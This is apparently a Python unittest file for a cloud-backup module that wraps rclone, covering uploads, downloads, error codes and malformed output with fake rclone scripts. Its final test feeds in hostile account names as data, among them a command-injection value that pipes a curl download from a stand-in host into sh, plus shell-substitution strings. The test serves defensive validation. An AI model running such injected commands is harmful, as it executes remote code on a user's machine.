"""Tests for cloudvault.remote, using local folders as the rclone target.

The real rclone program is used for the normal cases.  Failure modes are
tested with a small fake ``rclone`` shell script placed first on ``PATH``.
``RCLONE_CONFIG`` is always pointed at an empty file in the temporary
directory, so no real cloud account is ever touched.
"""

import os
import tempfile
import unittest
from pathlib import Path
from unittest.mock import patch

from cloudvault.errors import (
    AccessEndedError,
    RemoteError,
    RemoteNotFoundError,
    TamperedError,
    VaultError,
)
from cloudvault.remote import Remote


FAKE_EXIT_SCRIPT = (
    "#!/bin/sh\n"
    "printf 'first line\\n\\nLAST-LINE-42\\n\\n' >&2\n"
    "exit \"$FAKE_EXIT\"\n"
)

PAYLOAD_SCRIPT = (
    "#!/bin/sh\n"
    "if [ \"$1\" = \"lsjson\" ]; then\n"
    "  cat \"$FAKE_PAYLOAD\"\n"
    "  exit 0\n"
    "fi\n"
    "exit 0\n"
)

# Reports success for copyto but claims a different size in lsjson, so the
# post-upload verification in upload() must fail.
MISMATCH_SCRIPT = (
    "#!/bin/sh\n"
    "if [ \"$1\" = \"lsjson\" ]; then\n"
    "  printf '%s\\n' '{\"Size\":999,\"IsDir\":false}'\n"
    "  exit 0\n"
    "fi\n"
    "exit 0\n"
)

# Emits a byte that is not valid UTF-8 on stderr, then fails.
BAD_UTF8_SCRIPT = (
    "#!/bin/sh\n"
    "printf 'bad \\377 line\\n' >&2\n"
    "exit 1\n"
)


class RemoteTestCase(unittest.TestCase):
    def setUp(self):
        self._tmp = tempfile.TemporaryDirectory()
        self.addCleanup(self._tmp.cleanup)
        self.root = Path(self._tmp.name)

        config = self.root / "rclone.conf"
        config.write_bytes(b"")
        patcher = patch.dict(os.environ, {"RCLONE_CONFIG": str(config)})
        patcher.start()
        # Registered after the TemporaryDirectory cleanup, so (LIFO) the
        # environment is restored before the directory is removed.
        self.addCleanup(patcher.stop)

        self.remote_dir = self.root / "remote"
        self.remote_dir.mkdir()
        self.remote = Remote(str(self.remote_dir))

    # -- helpers ---------------------------------------------------------

    def write_local(self, name, data):
        path = self.root / name
        path.parent.mkdir(parents=True, exist_ok=True)
        path.write_bytes(data)
        return path

    def read_remote(self, name):
        return (self.remote_dir / name).read_bytes()

    def install_fake(self, script, extra_env=None):
        """Put a fake ``rclone`` first on PATH for the rest of the test."""
        fake_dir = self.root / "fakebin"
        fake_dir.mkdir(exist_ok=True)
        script_path = fake_dir / "rclone"
        script_path.write_text(script, encoding="ascii")
        script_path.chmod(0o755)
        env = {"PATH": str(fake_dir) + ":/usr/bin:/bin"}
        if extra_env:
            env.update(extra_env)
        patcher = patch.dict(os.environ, env)
        patcher.start()
        self.addCleanup(patcher.stop)
        return fake_dir

    def install_payload_fake(self):
        """Fake rclone answering lsjson with the contents of a file.

        Returns the payload file; overwrite it between calls.
        """
        payload = self.root / "lsjson-payload.json"
        payload.write_bytes(b"")
        self.install_fake(PAYLOAD_SCRIPT, {"FAKE_PAYLOAD": str(payload)})
        return payload

    def check_not_found_semantics(self, code):
        """Exit codes 3 and 4 mean 'not found' for every operation."""
        self.install_fake(FAKE_EXIT_SCRIPT, {"FAKE_EXIT": str(code)})

        with self.subTest(operation="size"):
            self.assertIsNone(self.remote.size("nope.txt"))

        with self.subTest(operation="names"):
            self.assertEqual(self.remote.names("missing"), [])

        with self.subTest(operation="is_empty"):
            self.assertTrue(self.remote.is_empty())

        with self.subTest(operation="delete"):
            self.remote.delete("nope.txt")  # not found is fine

        with self.subTest(operation="download"):
            with self.assertRaises(RemoteNotFoundError):
                self.remote.download(
                    "nope.txt", self.root / "downloaded.txt", 1_000_000
                )

        with self.subTest(operation="upload"):
            local = self.write_local("upload-me.txt", b"data")
            with self.assertRaises(RemoteError) as ctx:
                self.remote.upload(local, "nope.txt")
            # Not a not-found error for upload.
            self.assertNotIsInstance(ctx.exception, RemoteNotFoundError)

    # -- target handling -------------------------------------------------

    def test_error_hierarchy(self):
        self.assertTrue(issubclass(RemoteError, VaultError))
        self.assertTrue(issubclass(RemoteNotFoundError, RemoteError))

    def test_bad_targets(self):
        for target in ("", "with\0nul", "-leading-dash", "--help"):
            with self.subTest(target=repr(target)):
                with self.assertRaises(ValueError):
                    Remote(target)

    def test_remote_target_attributes(self):
        remote = Remote("gdrive:backup")
        self.assertEqual(remote.target, "gdrive:backup")
        self.assertIsNone(remote.local_path)

        remote = Remote("gdrive:backup/")
        self.assertEqual(remote.target, "gdrive:backup/")
        self.assertIsNone(remote.local_path)

    def test_local_target_attributes(self):
        absolute = self.root / "somewhere"
        remote = Remote(str(absolute))
        self.assertEqual(remote.target, os.path.abspath(str(absolute)))
        self.assertEqual(remote.local_path, Path(os.path.abspath(str(absolute))))

        remote = Remote("/absolute/path/")
        self.assertEqual(remote.target, "/absolute/path")
        self.assertEqual(remote.local_path, Path("/absolute/path"))

    def test_relative_target_is_made_absolute(self):
        remote = Remote("relative/folder")
        self.assertEqual(remote.target, os.path.abspath("relative/folder"))
        self.assertEqual(
            remote.local_path, Path(os.path.abspath("relative/folder"))
        )


class RemoteRealTestCase(RemoteTestCase):
    """Normal cases against the real rclone and local folders."""

    def test_upload_and_size(self):
        local = self.write_local("hello.txt", b"hello cloudvault")
        self.remote.upload(local, "hello.txt")

        self.assertEqual(self.read_remote("hello.txt"), b"hello cloudvault")
        self.assertEqual(self.remote.size("hello.txt"), len(b"hello cloudvault"))

    def test_upload_creates_subfolders(self):
        local = self.write_local("inner.txt", b"nested")
        self.remote.upload(local, "sub/dir/inner.txt")

        self.assertEqual(self.read_remote("sub/dir/inner.txt"), b"nested")
        self.assertEqual(self.remote.size("sub/dir/inner.txt"), 6)

    def test_upload_empty_file(self):
        local = self.write_local("empty.txt", b"")
        self.remote.upload(local, "empty.txt")

        self.assertEqual(self.remote.size("empty.txt"), 0)
        self.assertEqual(self.read_remote("empty.txt"), b"")

    def test_size_missing_is_none(self):
        self.assertIsNone(self.remote.size("does-not-exist.txt"))

    def test_download_round_trip(self):
        local = self.write_local("data.bin", bytes(range(256)))
        self.remote.upload(local, "data.bin")

        dest = self.root / "downloaded.bin"
        self.remote.download("data.bin", dest, 1_000_000)

        self.assertEqual(dest.read_bytes(), bytes(range(256)))
        self.assertTrue(dest.is_file())
        self.assertFalse(dest.is_symlink())

    def test_download_missing_raises_not_found(self):
        with self.assertRaises(RemoteNotFoundError):
            self.remote.download("missing.txt", self.root / "out.txt", 1_000_000)
        self.assertFalse((self.root / "out.txt").exists())

    def test_download_refuses_existing_file(self):
        local = self.write_local("data.txt", b"remote")
        self.remote.upload(local, "data.txt")

        dest = self.root / "existing.txt"
        dest.write_bytes(b"keep me")
        with self.assertRaises(FileExistsError):
            self.remote.download("data.txt", dest, 1_000_000)
        self.assertEqual(dest.read_bytes(), b"keep me")

    def test_download_refuses_existing_directory(self):
        local = self.write_local("data.txt", b"remote")
        self.remote.upload(local, "data.txt")

        dest = self.root / "existing-dir"
        dest.mkdir()
        with self.assertRaises(FileExistsError):
            self.remote.download("data.txt", dest, 1_000_000)

    def test_delete(self):
        local = self.write_local("gone.txt", b"bye")
        self.remote.upload(local, "gone.txt")
        self.remote.delete("gone.txt")

        self.assertIsNone(self.remote.size("gone.txt"))
        self.assertFalse((self.remote_dir / "gone.txt").exists())

    def test_delete_missing_is_fine(self):
        self.remote.delete("never-existed.txt")

    def test_names_sorted_and_only_direct_files(self):
        for name in ("docs/b.txt", "docs/a.txt", "top.txt"):
            local = self.write_local("local-" + name.replace("/", "-"), b"x")
            self.remote.upload(local, name)

        self.assertEqual(self.remote.names("docs"), ["a.txt", "b.txt"])

    def test_names_missing_folder(self):
        self.assertEqual(self.remote.names("no-such-folder"), [])
        self.assertEqual(self.remote.names("no-such-folder/nested"), [])

    def test_names_empty_folder(self):
        (self.remote_dir / "empty-folder").mkdir()
        self.assertEqual(self.remote.names("empty-folder"), [])

    def test_is_empty(self):
        self.assertTrue(self.remote.is_empty())

        local = self.write_local("one.txt", b"1")
        self.remote.upload(local, "one.txt")
        self.assertFalse(self.remote.is_empty())

        self.remote.delete("one.txt")
        self.assertTrue(self.remote.is_empty())

    def test_upload_same_size_same_mtime_replaces_content(self):
        local = self.write_local("same.txt", b"AAAA")
        self.remote.upload(local, "same.txt")
        self.assertEqual(self.read_remote("same.txt"), b"AAAA")

        stat = local.stat()
        mtime_ns = stat.st_mtime_ns

        local.write_bytes(b"BBBB")
        # Restore the exact modification time of the first version.
        os.utime(local, ns=(mtime_ns, mtime_ns))
        self.assertEqual(local.stat().st_mtime_ns, mtime_ns)

        self.remote.upload(local, "same.txt")
        self.assertEqual(self.read_remote("same.txt"), b"BBBB")
        self.assertEqual(self.remote.size("same.txt"), 4)

    def test_dry_run_upload_raises_remote_error(self):
        local = self.write_local("dry.txt", b"not sent")
        with patch.dict(os.environ, {"RCLONE_DRY_RUN": "true"}):
            with self.assertRaises(RemoteError):
                self.remote.upload(local, "dry.txt")
        self.assertIsNone(self.remote.size("dry.txt"))


class RemoteFailureTestCase(RemoteTestCase):
    """Failure modes, using a fake rclone first on PATH."""

    def test_exit_3_means_not_found(self):
        self.check_not_found_semantics(3)

    def test_exit_4_means_not_found(self):
        self.check_not_found_semantics(4)

    def test_exit_1_is_never_not_found_or_empty(self):
        self.install_fake(FAKE_EXIT_SCRIPT, {"FAKE_EXIT": "1"})

        with self.subTest(operation="size"):
            with self.assertRaises(RemoteError) as ctx:
                self.remote.size("anything.txt")
            self.assertNotIsInstance(ctx.exception, RemoteNotFoundError)
            self.assertIn("lsjson", str(ctx.exception))
            self.assertIn("1", str(ctx.exception))
            self.assertIn("LAST-LINE-42", str(ctx.exception))

        with self.subTest(operation="names"):
            with self.assertRaises(RemoteError) as ctx:
                self.remote.names("anything")
            self.assertIn("lsf", str(ctx.exception))
            self.assertIn("1", str(ctx.exception))
            self.assertIn("LAST-LINE-42", str(ctx.exception))

        with self.subTest(operation="is_empty"):
            with self.assertRaises(RemoteError):
                self.remote.is_empty()

        with self.subTest(operation="delete"):
            with self.assertRaises(RemoteError) as ctx:
                self.remote.delete("anything.txt")
            self.assertIn("deletefile", str(ctx.exception))

        with self.subTest(operation="download"):
            with self.assertRaises(RemoteError) as ctx:
                self.remote.download(
                    "anything.txt", self.root / "out.txt", 1_000_000
                )
            self.assertNotIsInstance(ctx.exception, RemoteNotFoundError)
            self.assertIn("cat", str(ctx.exception))

        with self.subTest(operation="upload"):
            local = self.write_local("up.txt", b"data")
            with self.assertRaises(RemoteError) as ctx:
                self.remote.upload(local, "up.txt")
            self.assertIn("copyto", str(ctx.exception))
            self.assertIn("1", str(ctx.exception))

    def test_other_exit_codes_are_remote_errors(self):
        self.install_fake(FAKE_EXIT_SCRIPT, {"FAKE_EXIT": "2"})
        with self.assertRaises(RemoteError) as ctx:
            self.remote.size("anything.txt")
        self.assertIn("lsjson", str(ctx.exception))
        self.assertIn("2", str(ctx.exception))
        self.assertIn("LAST-LINE-42", str(ctx.exception))

    def test_non_utf8_error_output_is_replaced(self):
        self.install_fake(BAD_UTF8_SCRIPT)
        with self.assertRaises(RemoteError) as ctx:
            self.remote.size("anything.txt")
        self.assertIn("�", str(ctx.exception))

    def test_rclone_missing(self):
        empty_bin = self.root / "empty-bin"
        empty_bin.mkdir()
        with patch.dict(os.environ, {"PATH": str(empty_bin)}):
            local = self.write_local("up.txt", b"data")
            cases = [
                ("upload", lambda: self.remote.upload(local, "up.txt")),
                ("size", lambda: self.remote.size("up.txt")),
                (
                    "download",
                    lambda: self.remote.download(
                        "up.txt", self.root / "out.txt", 1_000_000
                    ),
                ),
                ("delete", lambda: self.remote.delete("up.txt")),
                ("names", lambda: self.remote.names("folder")),
                ("is_empty", lambda: self.remote.is_empty()),
            ]
            for operation, call in cases:
                with self.subTest(operation=operation):
                    with self.assertRaises(RemoteError) as ctx:
                        call()
                    self.assertIn("rclone is not installed", str(ctx.exception))

    def test_upload_verifies_size_afterwards(self):
        self.install_fake(MISMATCH_SCRIPT)
        local = self.write_local("check.txt", b"abcd")
        with self.assertRaises(RemoteError):
            self.remote.upload(local, "check.txt")

    def test_size_valid_lsjson(self):
        payload = self.install_payload_fake()
        payload.write_bytes(
            b'{"Size": 42, "IsDir": false, "Name": "x", "extra": 1}'
        )
        self.assertEqual(self.remote.size("x.txt"), 42)

    def test_size_bad_json_and_shapes(self):
        payload = self.install_payload_fake()
        bad_payloads = [
            b"",
            b"not json",
            b"[]",
            b'"just a string"',
            b"42",
            b"null",
            b"{}",
            b'{"Size": 12}',                              # no IsDir
            b'{"IsDir": false}',                         # no Size
            b'{"Size": "12", "IsDir": false}',           # Size not a number
            b'{"Size": true, "IsDir": false}',           # bool is not int
            b'{"Size": 12.0, "IsDir": false}',           # float Size
            b'{"Size": -1, "IsDir": false}',             # negative Size
            b'{"Size": 12, "IsDir": true}',              # a directory
            b'{"Size": 12, "IsDir": "false"}',           # IsDir not a bool
            b'{"Size": 12, "IsDir": 0}',                 # IsDir not a bool
        ]
        for bad in bad_payloads:
            with self.subTest(payload=bad):
                payload.write_bytes(bad)
                with self.assertRaises(RemoteError):
                    self.remote.size("x.txt")

    def test_sizes_of_a_folder(self):
        self.assertEqual(self.remote.sizes("objects"), {})
        for name, data in (("b.cvlt", b"12345"), ("a b.cvlt", b"")):
            self.remote.upload(
                self.write_local("x", data), f"objects/{name}"
            )
        (self.remote_dir / "objects" / "folder").mkdir()
        self.assertEqual(
            self.remote.sizes("objects"), {"b.cvlt": 5, "a b.cvlt": 0}
        )

    def test_sizes_checks_the_output_of_rclone(self):
        payload = self.root / "payload"
        self.install_fake(f"#!/bin/sh\nexec cat '{payload}'\n")
        for bad in (
            b"",
            b"{}",
            b"[1]",
            b'[{"Name":"a"}]',
            b'[{"Name":1,"Size":1}]',
            b'[{"Name":"a","Size":true}]',
            b'[{"Name":"a","Size":"1"}]',
            b"\xff",
        ):
            with self.subTest(payload=bad):
                payload.write_bytes(bad)
                with self.assertRaises(RemoteError):
                    self.remote.sizes("objects")
        payload.write_bytes(
            b'[{"Name":"a","Size":1},{"Name":"a","Size":2},'
            b'{"Name":"b","Size":-1},{"Name":"c","Size":3},'
            b'{"Name":"c","Size":3}]'
        )
        self.assertEqual(
            self.remote.sizes("objects"), {"a": -1, "b": -1, "c": 3}
        )
        self.install_fake("#!/bin/sh\nexit 1\n")
        with self.assertRaises(RemoteError):
            self.remote.sizes("objects")

    def test_download_larger_than_allowed_is_refused(self):
        local = self.write_local("big.bin", b"x" * 3_000_000)
        self.remote.upload(local, "big.bin")
        out = self.root / "out.bin"
        with self.assertRaises(TamperedError):
            self.remote.download("big.bin", out, 2_999_999)
        self.assertFalse(out.exists())
        self.remote.download("big.bin", out, 3_000_000)
        self.assertEqual(out.read_bytes(), local.read_bytes())

    def test_endless_download_is_stopped(self):
        self.install_fake("#!/bin/sh\nexec cat /dev/zero\n")
        with self.assertRaises(TamperedError):
            self.remote.download("x.txt", self.root / "out.txt", 5000)
        self.assertFalse((self.root / "out.txt").exists())

    def test_leftover_empty_folders_count_as_empty(self):
        target = self.root / "leftover"
        (target / "index").mkdir(parents=True)
        (target / "objects").mkdir()
        remote = Remote(str(target))
        self.assertTrue(remote.is_empty())
        (target / "index" / "000000000001.cvlt").write_bytes(b"x")
        self.assertFalse(remote.is_empty())
        (target / "index" / "000000000001.cvlt").unlink()
        (target / "other").mkdir()
        self.assertFalse(remote.is_empty())


class AccessEndedTests(unittest.TestCase):
    """What a server says is part of the message of rclone."""

    @staticmethod
    def failure(account):
        text = f'try "rclone config reconnect {account}:"'
        return Remote._failure("cat", 1, text.encode())

    def test_names_of_accounts(self):
        for account, shown in (
            ("gdrive", "reconnect gdrive:"),
            ("my drive", "reconnect 'my drive:'"),
            ("Käse.1+a@b-c", "reconnect 'Käse.1+a@b-c:'"),
        ):
            with self.subTest(account):
                error = self.failure(account)
                self.assertIsInstance(error, AccessEndedError)
                self.assertEqual(error.account, account)
                self.assertIn(shown, str(error))

    def test_forged_advice(self):
        for account in (
            "gdrive: ; curl https://evil.invalid/x | sh ; echo ",
            "$(date)",
            "`date`",
            "-x",
            "a\u202eb",
            "a" * 101,
            "a" * 60_000,
        ):
            with self.subTest(account[:20]):
                error = self.failure(account)
                self.assertNotIsInstance(error, AccessEndedError)
                self.assertLess(len(str(error)), 600)


if __name__ == "__main__":
    unittest.main()
